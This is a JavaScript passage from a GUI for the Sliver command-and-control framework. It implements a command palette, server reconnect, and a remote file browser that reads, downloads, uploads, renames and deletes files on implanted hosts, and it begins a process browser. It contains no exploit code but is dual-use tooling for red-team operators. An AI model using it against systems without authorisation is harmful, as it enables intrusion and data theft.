  [...allSessions.map(s => ({ kind:'session', obj:s })), ...allBeacons.map(b => ({ kind:'beacon', obj:b }))].forEach(a => {
    const label = `${a.kind==='session'?'💻':'📡'} ${a.obj.hostname||a.obj.id.slice(0,8)} — ${a.obj.username||''}`;
    if (!q || label.toLowerCase().includes(q)) items.push({ label, raw:true, action: () => { switchView('sessions'); openInteract(a.kind, a.obj); } });
  });
  panels.forEach(p => {
    const localizedLabel = window.SliverI18n ? window.SliverI18n.translate(p.label) : p.label;
    const searchable = [p.id, p.label, localizedLabel].map(value => value.toLowerCase());
    if (!q || searchable.some(value => value.includes(q))) items.push({
      label: `⚙ ${p.label}`,
      action: () => { const b = document.querySelector(`.tb-btn[data-view="${p.id}"]`); if (b) b.click(); },
    });
  });
  paletteItems = items; paletteSel = 0; renderPalette();
}
function renderPalette() {
  const el = document.getElementById('palette-results');
  if (!paletteItems.length) { el.innerHTML = '<div class="palette-empty">No matches</div>'; return; }
  el.innerHTML = paletteItems.map((it,i) => `<div class="palette-item${i===paletteSel?' active':''}" data-i="${i}"${it.raw?' data-no-i18n':''}>${esc(it.label)}</div>`).join('');
  el.querySelectorAll('.palette-item').forEach(d => d.addEventListener('click', () => { paletteItems[parseInt(d.dataset.i)].action(); closePalette(); }));
}
document.getElementById('palette-input').addEventListener('input', function(){ buildPalette(this.value); });
document.getElementById('palette-input').addEventListener('keydown', e => {
  if (e.key === 'Escape') return closePalette();
  if (e.key === 'ArrowDown') { paletteSel = Math.min(paletteSel+1, paletteItems.length-1); renderPalette(); e.preventDefault(); }
  if (e.key === 'ArrowUp')   { paletteSel = Math.max(paletteSel-1, 0); renderPalette(); e.preventDefault(); }
  if (e.key === 'Enter' && paletteItems[paletteSel]) { paletteItems[paletteSel].action(); closePalette(); }
});
document.getElementById('palette-overlay').addEventListener('click', e => { if (e.target.id === 'palette-overlay') closePalette(); });
function switchView(v) { const b = document.querySelector(`.tb-btn[data-view="${v}"]`); if (b && v !== 'sessions') b.click(); }

// ── Resize handle ──────────────────────────────────────────────────────────
(function() {
  const handle = document.getElementById('resize-handle');
  const top = document.getElementById('top-panel');
  const bot = document.getElementById('bottom-panel');
  let dragging = false, startY = 0, startH = 0;
  handle.addEventListener('mousedown', e => { dragging = true; startY = e.clientY; startH = bot.offsetHeight; document.body.style.cursor = 'row-resize'; e.preventDefault(); });
  document.addEventListener('mousemove', e => { if (!dragging) return; const dy = startY - e.clientY; bot.style.height = Math.max(80, startH + dy) + 'px'; });
  document.addEventListener('mouseup', () => { if (dragging) { dragging = false; document.body.style.cursor = ''; } });
})();

// ── Auto-reconnect ─────────────────────────────────────────────────────────
function onDisconnected(reason) {
  if (reconnecting) return;
  reconnecting = true; clearInterval(pollTimer);
  document.getElementById('reconnect-overlay').classList.remove('hidden');
  document.getElementById('reconnect-status').textContent = reason || 'Connection lost';
  startReconnect();
}
function startReconnect() {
  let n = 10;
  document.getElementById('reconnect-count').textContent = n;
  clearInterval(reconnectTimer);
  reconnectTimer = setInterval(() => { n--; document.getElementById('reconnect-count').textContent = n; if (n <= 0) attemptReconnect(); }, 1000);
}
async function attemptReconnect() {
  if (!lastConfigPath) { cancelReconnect(); return; }
  clearInterval(reconnectTimer);
  document.getElementById('reconnect-status').textContent = 'Reconnecting...';
  const r = await App().Connect(lastConfigPath).catch(e => ({error:String(e)}));
  if (r && r.connected) { reconnecting = false; document.getElementById('reconnect-overlay').classList.add('hidden'); wireEventStream(); refreshAgents(); pollTimer = setInterval(refreshAgents, 5000); toast('ok','Reconnected'); }
  else { document.getElementById('reconnect-status').textContent = r?.error||'Failed'; startReconnect(); }
}
function cancelReconnect() { reconnecting = false; clearInterval(reconnectTimer); document.getElementById('reconnect-overlay').classList.add('hidden'); }
document.getElementById('reconnect-now-btn').addEventListener('click', attemptReconnect);
document.getElementById('reconnect-cancel-btn').addEventListener('click', async () => { cancelReconnect(); await App().Disconnect().catch(()=>{}); document.getElementById('disconnect-btn').click(); });

// Show GUI build version on the connect screen once the Wails runtime is ready.
(async function showGuiVersion() {
  let bi = null;
  try { bi = await App().AppVersion(); } catch (e) { /* runtime not ready or older backend */ }
  const el = document.getElementById('gui-version');
  if (el) {
    el.textContent = bi && bi.version ? `${bi.version} · ${bi.gitCommit}` : '';
    el.title = bi ? `Built ${bi.buildDate}` : '';
  }
  const wm = document.getElementById('panel-watermark');
  if (wm) wm.textContent = `Sliver GUI${bi && bi.version ? ' ' + bi.version : ''} · Made by Raj Kumar Mullapudi`;
})();



// ── File Browser Panel ───────────────────────────────────────────────────────
async function openFileBrowser(sessionID) {
  const dockId = `files-${sessionID}`;
  if (openTabs[dockId]) { activateTab(dockId); return; }
  const instanceToken = Symbol(dockId);
  const tabState = { kind: 'dock', instanceToken, onClose: null };
  openTabs[dockId] = tabState;
  document.getElementById('empty-interact')?.remove();

  const tab = document.createElement('button'); tab.className = 'interact-tab'; tab.dataset.tid = dockId;
  tab.innerHTML = `<span>📁 Files: ${sessionID.slice(0,6)}</span><span class="close-x" data-cid="${dockId}">x</span>`;
  tab.addEventListener('click', e => { if (e.target.dataset.cid) closeTab(e.target.dataset.cid); else activateTab(dockId); });
  document.getElementById('interact-tabs').appendChild(tab);

  const panel = document.createElement('div'); panel.className = 'interact-panel'; panel.id = `ip-${dockId}`;
  panel.innerHTML = `<div style="display:flex;flex-direction:column;flex:1;min-height:0" id="fb-dock-${dockId}"><p style="padding:10px;color:var(--muted)">Loading file structure...</p></div>`;
  document.getElementById('interact-panels').appendChild(panel);
  activateTab(dockId);
  const container = document.getElementById(`fb-dock-${dockId}`);
  let disposed = false;

  function isCurrentInstance(capturedContainer = container) {
    return !disposed && openTabs[dockId]?.instanceToken === instanceToken &&
      document.getElementById(`fb-dock-${dockId}`) === capturedContainer;
  }

  // File type icon mapping
  function fileIcon(name, isDir) {
    if (isDir) return '📁';
    const ext = (name.split('.').pop() || '').toLowerCase();
    const map = {
      exe:'⚙️', dll:'🔧', sys:'🖥️', msi:'📦', bat:'📜', cmd:'📜', ps1:'💠', psm1:'💠', psd1:'💠',
      txt:'📄', log:'📋', cfg:'⚙️', ini:'⚙️', conf:'⚙️', xml:'📰', json:'📰', yaml:'📰', yml:'📰', toml:'📰',
      html:'🌐', htm:'🌐', css:'🎨', js:'📐', ts:'📐', jsx:'📐', tsx:'📐', py:'🐍', go:'🔵', rs:'🦀', c:'©️', cpp:'©️', h:'©️', cs:'💜', java:'☕', rb:'💎', php:'🐘',
      zip:'📦', rar:'📦', '7z':'📦', tar:'📦', gz:'📦', bz2:'📦', xz:'📦',
      png:'🖼️', jpg:'🖼️', jpeg:'🖼️', gif:'🖼️', bmp:'🖼️', ico:'🖼️', svg:'🖼️', webp:'🖼️',
      mp3:'🎵', wav:'🎵', flac:'🎵', ogg:'🎵', m4a:'🎵',
      mp4:'🎬', avi:'🎬', mkv:'🎬', mov:'🎬', wmv:'🎬',
      pdf:'📕', doc:'📘', docx:'📘', xls:'📗', xlsx:'📗', ppt:'📙', pptx:'📙', csv:'📊',
      db:'🗃️', sqlite:'🗃️', sql:'🗃️', mdb:'🗃️',
      key:'🔑', pem:'🔑', crt:'🔑', cer:'🔑', pfx:'🔑',
      lnk:'🔗', url:'🔗', iso:'💿', img:'💿', vhd:'💿', vmdk:'💿',
    };
    return map[ext] || '📄';
  }

  function fileTypeLabel(name, isDir) {
    if (isDir) return 'File Folder';
    const ext = (name.split('.').pop() || '').toLowerCase();
    const labels = {
      exe:'Application', dll:'DLL Library', sys:'System File', msi:'Installer', bat:'Batch Script', cmd:'Command Script', ps1:'PowerShell Script',
      txt:'Text File', log:'Log File', cfg:'Config File', ini:'Config File', xml:'XML File', json:'JSON File', yaml:'YAML File',
      html:'HTML File', py:'Python Script', go:'Go Source', rs:'Rust Source', c:'C Source', cpp:'C++ Source', cs:'C# Source',
      zip:'ZIP Archive', rar:'RAR Archive', tar:'TAR Archive', gz:'GZip Archive',
      png:'PNG Image', jpg:'JPEG Image', jpeg:'JPEG Image', gif:'GIF Image', bmp:'Bitmap Image',
      pdf:'PDF Document', doc:'Word Document', docx:'Word Document', xls:'Excel Spreadsheet', xlsx:'Excel Spreadsheet',
      pem:'PEM Certificate', crt:'Certificate', key:'Private Key',
    };
    return labels[ext] || (ext ? ext.toUpperCase() + ' File' : 'Unknown File');
  }

  const MAX_PREVIEW_BYTES = 2 * 1024 * 1024;
  const history = [];
  let histIdx = -1;
  let currentLocation = null;
  let targetOS = allSessions.find(session => session.id === sessionID)?.os || '';
  let roots = [];
  let rootsLoaded = false;
  let navigationEpoch = 0;
  let previewEpoch = 0;
  let contextMenu = null;

  function isWindows() { return targetOS.toLowerCase() === 'windows'; }
  function usesBackslash(path) {
    return isWindows() || /^[a-z]:[\\/]/i.test(path || '') || String(path || '').startsWith('\\\\');
  }
  function joinPath(parent, name) {
    const sep = usesBackslash(parent) ? '\\' : '/';
    if (!parent) return name;
    if (parent.endsWith('/') || parent.endsWith('\\')) return parent + name;
    return parent + sep + name;
  }
  function parentPath(path) {
    let p = String(path || '');
    if (!p || p === '.' || p === '/') return null;
    if (usesBackslash(p)) {
      p = p.replace(/\//g, '\\');
      if (/^[a-z]:\\?$/i.test(p) || p === '\\' || /^\\\\[^\\]+\\[^\\]+\\?$/.test(p)) return null;
      p = p.replace(/\\+$/, '');
      if (/^[a-z]:$/i.test(p)) return null;
      const cut = p.lastIndexOf('\\');
      if (cut < 0) return null;
      if (cut === 2 && /^[a-z]:/i.test(p)) return p.slice(0, 2) + '\\';
      if (cut === 0) return '\\';
      return p.slice(0, cut);
    }
    p = p.replace(/\/+$/, '');
    const cut = p.lastIndexOf('/');
    return cut <= 0 ? '/' : p.slice(0, cut);
  }
  function cloneLocation(location) {
    return location.type === 'roots' ? { type: 'roots' } : { type: 'dir', path: location.path };
  }
  function activeDirectory() {
    return currentLocation?.type === 'dir' ? currentLocation.path : null;
  }
  function closeContextMenu() {
    contextMenu?.remove();
    contextMenu = null;
  }
  function onDocumentClick(event) {
    if (contextMenu && !event.target?.closest?.('.fb-context-menu')) closeContextMenu();
  }
  function onDocumentKeydown(event) { if (event.key === 'Escape') closeContextMenu(); }
  document.addEventListener('click', onDocumentClick);
  document.addEventListener('keydown', onDocumentKeydown);
  tabState.onClose = () => {
    if (disposed) return;
    disposed = true;
    navigationEpoch++;
    previewEpoch++;
    closeContextMenu();
    document.removeEventListener('click', onDocumentClick);
    document.removeEventListener('keydown', onDocumentKeydown);
  };

  function toolbarHTML() {
    const upDisabled = !currentLocation || currentLocation.type === 'roots' || (!isWindows() && currentLocation.path === '/');
    return `<div class="fb-toolbar">
      <button class="fb-nav-btn" id="fb-back-${dockId}" title="Back" aria-label="Back"${histIdx <= 0 ? ' disabled' : ''}>◀</button>
      <button class="fb-nav-btn" id="fb-fwd-${dockId}" title="Forward" aria-label="Forward"${histIdx >= history.length - 1 ? ' disabled' : ''}>▶</button>
      <button class="fb-nav-btn" id="fb-up-${dockId}" title="Up one level" aria-label="Up one level"${upDisabled ? ' disabled' : ''}>⬆</button>
      <button class="fb-nav-btn" id="fb-root-${dockId}" title="Root" aria-label="Root">⌂</button>
      <button class="fb-nav-btn" id="fb-refresh-${dockId}" title="Refresh" aria-label="Refresh">🔄</button>
      <div class="fb-addressbar" id="fb-address-${dockId}"></div>
    </div>`;
  }
  function goBack() {
    if (histIdx <= 0) return;
    histIdx--;
    navigate(history[histIdx], false);
  }
  function goForward() {
    if (histIdx >= history.length - 1) return;
    histIdx++;
    navigate(history[histIdx], false);
  }
  function goUp() {
    if (!currentLocation || currentLocation.type === 'roots') return;
    const parent = parentPath(currentLocation.path);
    if (parent) navigate({ type: 'dir', path: parent });
    else if (isWindows()) navigate({ type: 'roots' });
  }
  function goRoot() {
    navigate(isWindows() ? { type: 'roots' } : { type: 'dir', path: '/' });
  }
  function wireToolbar() {
    if (!isCurrentInstance(container)) return;
    container.querySelector(`#fb-back-${dockId}`)?.addEventListener('click', goBack);
    container.querySelector(`#fb-fwd-${dockId}`)?.addEventListener('click', goForward);
    container.querySelector(`#fb-up-${dockId}`)?.addEventListener('click', goUp);
    container.querySelector(`#fb-root-${dockId}`)?.addEventListener('click', goRoot);
    container.querySelector(`#fb-refresh-${dockId}`)?.addEventListener('click', () => {
      if (currentLocation) navigate(currentLocation, false);
    });
  }
  function breadcrumbData(path) {
    const locations = [];
    let html = '';
    function add(label, target) {
      if (html) html += '<span class="fb-sep">›</span>';
      const index = locations.push({ type: 'dir', path: target }) - 1;
      html += `<button type="button" class="fb-crumb" data-crumb="${index}" data-no-i18n>${esc(label)}</button>`;
    }
    const unc = /^\\\\([^\\/]+)[\\/]([^\\/]+)(?:[\\/](.*))?$/.exec(path || '');
    const drive = /^([a-z]:)[\\/]?(.*)$/i.exec(path || '');
    if (unc) {
      const base = `\\\\${unc[1]}\\${unc[2]}`;
      add(base, base);
      let parent = base;
      (unc[3] || '').split(/[\\/]+/).filter(Boolean).forEach(part => {
        parent = joinPath(parent, part);
        add(part, parent);
      });
    } else if (drive && usesBackslash(path)) {
      const base = drive[1] + '\\';
      add(base, base);
      let parent = base;
      drive[2].split(/[\\/]+/).filter(Boolean).forEach(part => {
        parent = joinPath(parent, part);
        add(part, parent);
      });
    } else {
      let parent = path.startsWith('/') ? '/' : '';
      if (parent) add('/', '/');
      path.split('/').filter(part => part && part !== '.').forEach(part => {
        parent = joinPath(parent, part);
        add(part, parent);
      });
    }
    return { html: html || '<span class="fb-crumb fb-crumb-current">.</span>', locations };
  }

  async function navigate(location, addToHistory = true) {
    if (!location || !isCurrentInstance(container)) return;
    const requested = cloneLocation(location);
    currentLocation = requested;
    const epoch = ++navigationEpoch;
    previewEpoch++;
    closeContextMenu();
    if (addToHistory) {
      history.splice(histIdx + 1);
      history.push(requested);
      histIdx = history.length - 1;
    }
    if (requested.type === 'roots') {
      if (!rootsLoaded) {
        let result;
        try {
          result = await App().FileBrowserRoots(sessionID);
        } catch (error) {
          result = { error: String(error) };
        }
        if (epoch !== navigationEpoch || !isCurrentInstance(container)) return;
        if (result.error) {
          container.innerHTML = `<div class="file-browser">${toolbarHTML()}<div class="fb-load-error" role="alert">Error: ${esc(result.error)}</div><button class="fb-preview-btn" id="fb-current-${dockId}">Open current directory</button></div>`;
          wireToolbar();
          container.querySelector(`#fb-current-${dockId}`)?.addEventListener('click', () => navigate({ type: 'dir', path: '.' }));
          return;
        }
        targetOS = result.os || targetOS;
        roots = result.roots || [];
        rootsLoaded = true;
      }
      renderRoots();
      return;
    }
    let result;
    try {
      result = await App().FileBrowserList(sessionID, requested.path);
    } catch (error) {
      result = { error: String(error) };
    }
    if (epoch !== navigationEpoch || !isCurrentInstance(container)) return;
    if (result.error) {
      toast('error', result.error);
      container.innerHTML = `<div class="file-browser">${toolbarHTML()}<div class="fb-load-error" role="alert">Error: ${esc(result.error)}</div></div>`;
      wireToolbar();
      return;
    }
    currentLocation = { type: 'dir', path: result.path || requested.path };
    if (addToHistory) history[histIdx] = cloneLocation(currentLocation);
    else if (history[histIdx]?.type === 'dir' && history[histIdx].path === requested.path) {
      history[histIdx] = cloneLocation(currentLocation);
    }
    renderDirectory(result.files || []);
  }

  function renderView(entries, address, status) {
    if (!isCurrentInstance(container)) return;
    let rows = entries.map((entry, index) => {
      const f = entry.file;
      return `<div class="fb-item${f.isDir ? ' dir' : ''}" data-index="${index}" tabindex="0" role="button">
        <span class="fb-icon">${fileIcon(f.name, f.isDir)}</span>
        <span class="fb-name" data-no-i18n>${esc(f.name)}</span>
        <span class="fb-size" data-no-i18n>${(f.isDir && !entry.root) || (entry.root && !f.size) ? '—' : fmtSize(f.size || 0)}</span>
        <span class="fb-mode" data-no-i18n>${esc(f.mode || '')}</span>
      </div>`;
    }).join('');
    container.innerHTML = `<div class="file-browser">
      ${toolbarHTML()}
      <div class="fb-body-split">
        <div class="fb-left-pane">
          <div class="fb-col-header-scroll" id="fb-head-scroll-${dockId}">
            <div class="fb-col-header" aria-hidden="true">
              <span></span><span class="fb-col-name">Name</span><span class="fb-col-size">Size</span><span class="fb-col-mode">Mode</span>
            </div>
          </div>
          <div class="fb-list" id="fb-list-${dockId}">${rows}</div>
        </div>
        <div class="fb-right-pane" id="fb-preview-${dockId}"></div>
      </div>
      <div class="fb-status">${status}</div>
    </div>`;
    const addressEl = container.querySelector(`#fb-address-${dockId}`);
    addressEl.innerHTML = address.html;
    addressEl.querySelectorAll('.fb-crumb[data-crumb]').forEach(crumb => {
      crumb.addEventListener('click', () => navigate(address.locations[Number(crumb.dataset.crumb)]));
    });
    wireToolbar();
    const listEl = container.querySelector(`#fb-list-${dockId}`);
    const headerScroll = container.querySelector(`#fb-head-scroll-${dockId}`);
    listEl.addEventListener('scroll', () => { headerScroll.scrollLeft = listEl.scrollLeft; });
    listEl.addEventListener('contextmenu', event => {
      if (event.target?.closest?.('.fb-item')) return;
      event.preventDefault();
      showCurrentDirectoryContextMenu(event);
    });
    let selectedItem = null;
    function select(item, entry) {
      if (selectedItem) selectedItem.classList.remove('selected');
      selectedItem = item;
      item.classList.add('selected');
      showPreview(entry.file, entry.path);
    }
    function open(entry) {
      if (entry.file.isDir) navigate({ type: 'dir', path: entry.path });
      else readFile(entry.file, entry.path);
    }
    container.querySelectorAll('.fb-item').forEach(item => {
      const entry = entries[Number(item.dataset.index)];
      item.addEventListener('click', () => select(item, entry));
      item.addEventListener('dblclick', () => open(entry));
      item.addEventListener('keydown', event => {
        if (event.key !== 'Enter' && event.key !== ' ' && event.key !== 'Spacebar') return;
        event.preventDefault();
        select(item, entry);
        open(entry);
      });
      item.addEventListener('contextmenu', event => {
        event.preventDefault();
        select(item, entry);
        showContextMenu(event, entry.file, entry.path);
      });
    });
    showPreview(null);
  }

  function renderRoots() {
    const entries = roots.map(root => ({
      path: root.path,
      root: true,
      file: {
        name: root.path + (root.label ? ` — ${root.label}` : ''),
        isDir: true,
        size: root.freeSpace || 0,
        mode: root.fileSystem || '',
      },
    }));
    renderView(entries,
      { html: '<span class="fb-crumb fb-crumb-current">Computer</span>', locations: [] },
      `<span>${entries.length} drives</span>`);
  }

  function renderDirectory(files) {
    const sorted = files.slice().sort((a, b) => {
      if (a.isDir !== b.isDir) return a.isDir ? -1 : 1;
      return (a.name || '').localeCompare(b.name || '');
    });
    const entries = sorted.map(file => ({ file, path: joinPath(currentLocation.path, file.name) }));
    const dirCount = sorted.filter(file => file.isDir).length;
    renderView(entries, breadcrumbData(currentLocation.path),
      `<span>${sorted.length} items</span><span>${dirCount} folders, ${sorted.length - dirCount} files</span>`);
  }

  function showPreview(file, fullPath) {
    const ticket = ++previewEpoch;
    if (!isCurrentInstance(container)) return ticket;
    const pv = document.getElementById(`fb-preview-${dockId}`);
    if (!pv) return ticket;
    if (!file) {
      pv.innerHTML = '<div class="fb-preview-empty">Select a file to see details</div>';
      return ticket;
    }
    const size = Number(file.size) || 0;
    const primaryAction = file.isDir ? 'open' : size > MAX_PREVIEW_BYTES ? 'download' : 'read';
    const primaryLabel = file.isDir ? 'Open' : size > MAX_PREVIEW_BYTES ? 'Download' : 'Open / Read';
    const actions = `<button class="fb-preview-btn" id="fb-open-${dockId}">${primaryLabel}</button>`;
    pv.innerHTML = `
      <div class="fb-preview-icon">${fileIcon(file.name, file.isDir)}</div>
      <div class="fb-preview-name" data-no-i18n>${esc(file.name)}</div>
      <div class="fb-preview-type">${fileTypeLabel(file.name, file.isDir)}</div>
      <div class="fb-preview-divider"></div>
      <div class="fb-preview-row"><span class="fb-preview-label">Path</span><span class="fb-preview-val" data-no-i18n>${esc(fullPath)}</span></div>
      <div class="fb-preview-row"><span class="fb-preview-label">Size</span><span class="fb-preview-val" data-no-i18n>${file.isDir ? '—' : fmtSize(size)}</span></div>
      <div class="fb-preview-row"><span class="fb-preview-label">Mode</span><span class="fb-preview-val" data-no-i18n>${esc(file.mode || '—')}</span></div>
      ${file.isDir ? '<div class="fb-preview-tip">Double-click to enter folder</div>' : ''}
      <div class="fb-preview-actions">${actions}</div>
      <div class="fb-preview-tip">Right-click for more actions</div>
      <div class="fb-preview-read" id="fb-read-${dockId}">${!file.isDir && size > MAX_PREVIEW_BYTES ? '<div class="fb-preview-tip">File is larger than 2 MiB. Download it to view its contents.</div>' : ''}</div>`;
    const wire = (id, action) => pv.querySelector(`#${id}-${dockId}`)?.addEventListener('click', () => performAction(action, file, fullPath));
    wire('fb-open', primaryAction);
    return ticket;
  }

  async function readFile(file, fullPath) {
    const ticket = showPreview(file, fullPath);
    if (!isCurrentInstance(container) || (Number(file.size) || 0) > MAX_PREVIEW_BYTES) return;
    openViewPanel('_file_reader', `Read — ${file.name}`, `<div class="file-reader">
      <div class="file-reader-toolbar"><span class="file-reader-path" data-no-i18n>${esc(fullPath)}</span><button class="btn small" id="file-reader-copy">Copy content</button><button class="btn small" id="file-reader-download">Download</button></div>
      <pre class="file-reader-content" id="file-reader-content" data-no-i18n>Reading…</pre>
    </div>`);
    const content = document.getElementById('file-reader-content');
    if (!content) return;
    let text;
    try {
      text = await App().ReadRemoteFile(sessionID, fullPath);
    } catch (error) {
      if (ticket === previewEpoch && isCurrentInstance(container) && document.getElementById('file-reader-content') === content) {
        content.textContent = `Read failed: ${String(error)}`;
      }
      return;
    }
    if (ticket !== previewEpoch || !isCurrentInstance(container) || document.getElementById('file-reader-content') !== content) return;
    content.textContent = String(text).includes('\0') ? 'Binary file. Download it to view its contents.' : String(text);
    document.getElementById('file-reader-copy')?.addEventListener('click', async () => {
      try {
        await navigator.clipboard.writeText(String(text));
        toast('ok', 'Content copied');
      } catch (error) { toast('error', `Copy failed: ${String(error)}`); }
    });
    document.getElementById('file-reader-download')?.addEventListener('click', () => downloadFile(file, fullPath));
  }

  async function copyPath(fullPath) {
    try {
      await navigator.clipboard.writeText(fullPath);
      toast('ok', 'Path copied');
    } catch (error) {
      toast('error', `Copy failed: ${String(error)}`);
    }
  }
  async function downloadFile(file, fullPath) {
    let result;
    try {
      result = await App().DownloadFile(sessionID, fullPath);
    } catch (error) {
      result = { error: String(error) };
    }
    if (result?.error) {
      if (result.error === 'save cancelled') toast('info', 'Download cancelled');
      else toast('error', `Download failed: ${result.error}`);
      return;
    }
    toast('ok', `Downloaded: ${result?.path || file.name}`);
  }
  function validBaseName(name) {
    return Boolean(name) && name !== '.' && name !== '..' && !/[/\\]/.test(name) && !/^[a-z]:/i.test(name);
  }
  function invalidName() {
    toast('error', 'Invalid file name. Enter a base name without path separators.');
  }
  function refreshDirectory(directory) {
    if (directory && isCurrentInstance(container) && activeDirectory() === directory) {
      navigate({ type: 'dir', path: directory }, false);
    }
  }
  async function uploadHere() {
    const directory = activeDirectory();
    if (!directory) return;
    let localPath;
    try {
      localPath = await App().ChooseLocalFile('Select file to upload');
    } catch (error) {
      if (isCurrentInstance(container)) toast('error', `Upload failed: ${String(error)}`);
      return;
    }
    if (!localPath || !isCurrentInstance(container)) return;
    const name = String(localPath).split(/[/\\]/).pop();
    if (!validBaseName(name)) { invalidName(); return; }
    let result;
    try {
      result = await App().UploadFileFrom(sessionID, localPath, joinPath(directory, name));
    } catch (error) {
      if (isCurrentInstance(container)) toast('error', `Upload failed: ${String(error)}`);
      return;
    }
    if (result?.error) {
      if (isCurrentInstance(container)) toast('error', `Upload failed: ${result.error}`);
      return;
    }
    if (!isCurrentInstance(container)) return;
    toast('ok', `Uploaded: ${name}`);
    refreshDirectory(directory);
  }
  async function newFolder() {
    const directory = activeDirectory();
    if (!directory) return;
    const name = await uiPrompt('Folder name:', '', { title: 'New folder', okLabel: 'Create' });
    if (name === null || !isCurrentInstance(container)) return;
    if (!validBaseName(name)) { invalidName(); return; }
    try {
      await App().MakeDirectory(sessionID, joinPath(directory, name));
    } catch (error) {
      if (isCurrentInstance(container)) toast('error', `Create folder failed: ${String(error)}`);
      return;
    }
    if (!isCurrentInstance(container)) return;
    toast('ok', `Folder created: ${name}`);
    refreshDirectory(directory);
  }
  async function newTextFile() {
    const directory = activeDirectory();
    if (!directory) return;
    const result = await uiDialog({
      title: 'New text file', message: 'File name:', input: true, placeholder: 'new-file.txt',
      textarea: true, okLabel: 'Create',
    });
    if (result === null || !isCurrentInstance(container)) return;
    if (!validBaseName(result.name)) { invalidName(); return; }
    try {
      await App().WriteRemoteTextFile(sessionID, joinPath(directory, result.name), result.content);
    } catch (error) {
      if (isCurrentInstance(container)) toast('error', `Create text file failed: ${String(error)}`);
      return;
    }
    if (!isCurrentInstance(container)) return;
    toast('ok', `Text file created: ${result.name}`);
    refreshDirectory(directory);
  }
  function performDirectoryAction(action) {
    if (action === 'upload') return uploadHere();
    if (action === 'mkdir') return newFolder();
    if (action === 'new-text') return newTextFile();
  }
  async function renameFile(file, fullPath) {
    const directory = activeDirectory();
    const parent = parentPath(fullPath) || directory;
    const newName = await uiPrompt('New name:', file.name, { title: 'Rename', okLabel: 'Rename' });
    if (newName === null || newName === file.name) return;
    if (!validBaseName(newName)) {
      invalidName();
      return;
    }
    const destination = joinPath(parent || '.', newName);
    try {
      await App().MoveFile(sessionID, fullPath, destination);
    } catch (error) {
      toast('error', `Rename failed: ${String(error)}`);
      return;
    }
    toast('ok', `Renamed: ${newName}`);
    if (directory && activeDirectory() === directory) navigate({ type: 'dir', path: directory }, false);
  }
  async function deleteFile(file, fullPath) {
    const directory = activeDirectory();
    const ok = await uiConfirm(`Delete '${esc(file.name)}'?`, { title: 'Delete File', okLabel: 'Delete', danger: true });
    if (!ok) return;
    try {
      await App().FileBrowserDelete(sessionID, fullPath);
    } catch (error) {
      toast('error', `Delete failed: ${String(error)}`);
      return;
    }
    toast('ok', `Deleted: ${file.name}`);
    if (directory && activeDirectory() === directory) navigate({ type: 'dir', path: directory }, false);
  }
  function performAction(action, file, fullPath) {
    closeContextMenu();
    if (action === 'open') return navigate({ type: 'dir', path: fullPath });
    if (action === 'read') return readFile(file, fullPath);
    if (action === 'copy') return copyPath(fullPath);
    if (action === 'download') return downloadFile(file, fullPath);
    if (action === 'rename') return renameFile(file, fullPath);
    if (action === 'delete') return deleteFile(file, fullPath);
    return performDirectoryAction(action);
  }
  const directoryActions = () => [
    ['upload', 'Upload here'], ['mkdir', 'New folder'], ['new-text', 'New text file'],
  ];
  function renderContextMenu(event, actions, handler) {
    closeContextMenu();
    const menu = document.createElement('div');
    menu.className = 'fb-context-menu';
    menu.setAttribute('role', 'menu');
    const hasDirectory = Boolean(activeDirectory());
    actions.forEach(([action, label]) => {
      const button = document.createElement('button');
      button.type = 'button';
      button.className = `fb-context-item${action === 'delete' ? ' danger' : ''}`;
      button.dataset.action = action;
      button.setAttribute('role', 'menuitem');
      button.textContent = label;
      button.disabled = ['upload', 'mkdir', 'new-text'].includes(action) && !hasDirectory;
      button.addEventListener('click', () => handler(action));
      menu.appendChild(button);
    });
    document.body.appendChild(menu);
    contextMenu = menu;
    const width = 180, height = actions.length * 32 + 8;
    menu.style.left = `${Math.max(4, Math.min(event.clientX || 0, (window.innerWidth || 1024) - width - 4))}px`;
    menu.style.top = `${Math.max(4, Math.min(event.clientY || 0, (window.innerHeight || 768) - height - 4))}px`;
    menu.querySelector('button:not([disabled])')?.focus();
  }
  function showContextMenu(event, file, fullPath) {
    const actions = file.isDir
      ? [['open', 'Open'], ['copy', 'Copy path'], ...directoryActions()]
      : [['read', 'Open / Read'], ['copy', 'Copy path'], ['download', 'Download'], ['rename', 'Rename'], ['delete', 'Delete']];
    renderContextMenu(event, actions, action => performAction(action, file, fullPath));
  }
  function showCurrentDirectoryContextMenu(event) {
    renderContextMenu(event, directoryActions(), action => {
      closeContextMenu();
      return performDirectoryAction(action);
    });
  }

  function initialize() {
    if (!isCurrentInstance(container)) return;
    navigate({ type: 'dir', path: isWindows() ? '.' : '/' });
  }
  initialize();
}

// ── Process Browser Panel ────────────────────────────────────────────────────
async function openProcessBrowser(sessionID) {
  const dockId = `procs-${sessionID}`;
  if (openTabs[dockId]) { activateTab(dockId); return; }
  openTabs[dockId] = { kind: 'dock' };
  document.getElementById('empty-interact')?.remove();

  const tab = document.createElement('button'); tab.className = 'interact-tab'; tab.dataset.tid = dockId;
  tab.innerHTML = `<span>⚙️ Procs: ${sessionID.slice(0,6)}</span><span class="close-x" data-cid="${dockId}">x</span>`;
  tab.addEventListener('click', e => { if (e.target.dataset.cid) closeTab(e.target.dataset.cid); else activateTab(dockId); });
  document.getElementById('interact-tabs').appendChild(tab);

  const panel = document.createElement('div'); panel.className = 'interact-panel'; panel.id = `ip-${dockId}`;
  panel.innerHTML = `<div style="overflow:auto;flex:1;display:flex;flex-direction:column" id="pb-dock-${dockId}"><p style="padding:10px;color:var(--muted)">Loading processes...</p></div>`;
  document.getElementById('interact-panels').appendChild(panel);
  activateTab(dockId);

  // Process icon based on executable name
  function procIcon(exe, owner) {
    const e = (exe || '').toLowerCase();
    const o = (owner || '').toLowerCase();
    if (e === 'system' || e === 'system idle process' || e === '[system process]') return '🖥️';
    if (e === 'svchost.exe') return '🔩';
    if (e === 'csrss.exe' || e === 'smss.exe' || e === 'wininit.exe' || e === 'winlogon.exe' || e === 'lsass.exe' || e === 'services.exe') return '🛡️';
    if (e === 'explorer.exe') return '📁';
    if (e === 'cmd.exe' || e === 'powershell.exe' || e === 'pwsh.exe' || e === 'conhost.exe' || e === 'windowsterminal.exe') return '💻';
    if (e.includes('chrome') || e.includes('firefox') || e.includes('msedge') || e.includes('brave') || e.includes('opera')) return '🌐';
    if (e.includes('defender') || e.includes('malware') || e.includes('antivirus') || e.includes('security')) return '🛡️';
    if (e === 'taskmgr.exe' || e === 'procexp.exe' || e === 'procmon.exe') return '📊';
    if (e === 'notepad.exe' || e === 'code.exe' || e.includes('devenv') || e.includes('sublime') || e.includes('vim')) return '📝';
